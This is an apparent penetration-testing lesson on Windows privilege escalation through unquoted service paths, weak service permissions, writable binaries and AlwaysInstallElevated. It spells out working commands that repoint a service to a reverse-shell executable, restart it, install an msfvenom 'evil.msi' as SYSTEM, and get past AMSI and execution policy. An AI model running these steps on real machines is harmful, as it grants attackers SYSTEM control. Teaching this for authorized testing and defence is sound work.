---
title: Service and Permission Misconfigurations
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [06-windows-privesc/01-windows-enumeration]
tools: [accesschk, sc, powerup, msfvenom]
lab-safe: yes
---

# Lesson 06.03 — Service and Permission Misconfigurations

> After this lesson you can escalate via unquoted service paths, weak service permissions, writable service binaries, and `AlwaysInstallElevated`.

## 1. Concept

Windows services run as SYSTEM. If you can control *what a service runs* or *reconfigure the service*, you run as SYSTEM when it (re)starts. The classic misconfigs:

- **Unquoted service path:** a path with spaces and no quotes lets Windows try `C:\Program.exe` first.
- **Weak service permissions:** you can change the service's binary path (`sc config binPath=`).
- **Writable service binary / directory:** replace the exe the service runs.
- **AlwaysInstallElevated:** any `.msi` installs as SYSTEM.

Analogy: the service is a SYSTEM-powered robot that runs whatever file a sign points to. If you can move the sign or repaint the file, the robot runs your code.

New terms (→ `GLOSSARY.md`): **unquoted path**, **binPath**, **service ACL**, **MSI**, **PowerUp**.

## 2. Why it matters

- **Defender's view:** quote service paths, lock service ACLs, keep binaries in write-protected dirs, never set AlwaysInstallElevated. All are audit findings.
- **Attacker's view:** reliable SYSTEM when no token privilege is available; `PowerUp.ps1`/winPEAS find these automatically.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `wmic service get name,pathname,startmode \| findstr /i /v "\"C:\\Windows"` | Find unquoted/odd paths |
| `accesschk.exe -uwcqv "user" <service>` | Check your rights on a service |
| `accesschk.exe -uwdq C:\Path\` | Check writable dirs |
| `sc qc <service>` | Show binPath + start type |
| `sc config <svc> binPath= "C:\temp\rev.exe"` | Repoint the service (if allowed) |
| `sc stop <svc> & sc start <svc>` | Restart to trigger |
| `reg query HKLM\...\Installer /v AlwaysInstallElevated` | Check MSI escalation |
| `powershell -ep bypass; . .\PowerUp.ps1; Invoke-AllChecks` | Automate all of the above |

## 4. Demonstration

**Unquoted service path.** Enumerate:

```powershell
wmic service get name,pathname,startmode | findstr /i /v "\"C:\Windows"
```

```text
VulnSvc   C:\Program Files\Vuln App\service.exe   Auto
```

Windows will try `C:\Program.exe`, then `C:\Program Files\Vuln.exe`, etc. If you can write to `C:\` or `C:\Program Files\`, drop a malicious `Vuln.exe` and restart the service → SYSTEM.

**Weak service permissions** (you can reconfigure it):

```powershell
accesschk.exe -uwcqv user VulnSvc      # SERVICE_CHANGE_CONFIG = win
sc config VulnSvc binPath= "C:\temp\rev.exe"
sc stop VulnSvc & sc start VulnSvc     # rev.exe runs as SYSTEM
```

**AlwaysInstallElevated** (both keys = 1):

```powershell
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msiexec /quiet /qn /i C:\temp\evil.msi     # evil.msi built with msfvenom → SYSTEM
```

What to notice: the space-before-quote in `binPath= "..."` is required by `sc`. Confirm your actual rights with `accesschk` before trying to reconfigure — guessing wastes exam time.

## 5. Hands-on practice

Target: *a lab Windows VM with a service misconfig.*

1. Run `PowerUp.ps1`'s `Invoke-AllChecks` and read the findings.
2. Enumerate unquoted service paths manually and cross-check.
3. Use `accesschk` to find a service you can reconfigure or a writable service binary.
4. Build a reverse-shell exe/msi with msfvenom; exploit one path to SYSTEM.
5. Check `AlwaysInstallElevated`; if set, pop a SYSTEM shell via `.msi`.

## 6. Verification

- [ ] I found a vulnerable service/permission by hand and with PowerUp.
- [ ] I confirmed my rights with accesschk before acting.
- [ ] I obtained a SYSTEM shell via a service misconfig.
- [ ] I understand the AlwaysInstallElevated condition (both keys = 1).

## 7. Check yourself

1. Why does an unquoted service path with spaces enable privesc?
2. What right must you have to use `sc config binPath=`?
3. What two registry values must both be set for AlwaysInstallElevated?
4. Why confirm permissions with accesschk first?

(Answers at the bottom.)

## 8. Ethics and safety note

Reconfiguring/replacing services gives SYSTEM and can break the service. Lab/authorized hosts only; restore service configs afterward if required. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the misconfig, accesschk proof, exploitation steps, and SYSTEM proof to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add windows-privesc 06.03 (services and permissions)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `sc config` access denied | No CHANGE_CONFIG | Try writable binary/dir or unquoted path instead |
| Service won't restart | No start rights / auto only | Reboot-triggered start; find another path |
| `msiexec` does nothing | Only one key set | Both HKCU and HKLM must be 1 |
| PowerUp blocked | AMSI/Defender | `-ep bypass`, AMSI bypass (lab), or do it manually |

## Further reading

- PowerUp/PrivEsc checks; accesschk docs; HackTricks "Windows services" privesc.

## Answers

1. Windows splits the path at spaces and tries each prefix as an exe, so a writable earlier prefix lets you plant code it runs as SYSTEM.
2. `SERVICE_CHANGE_CONFIG` (the right to modify the service configuration).
3. `HKCU` and `HKLM` `...\Installer\AlwaysInstallElevated` both set to `1`.
4. To know the exploit will work before spending time on it, and to pick the right technique instead of guessing.
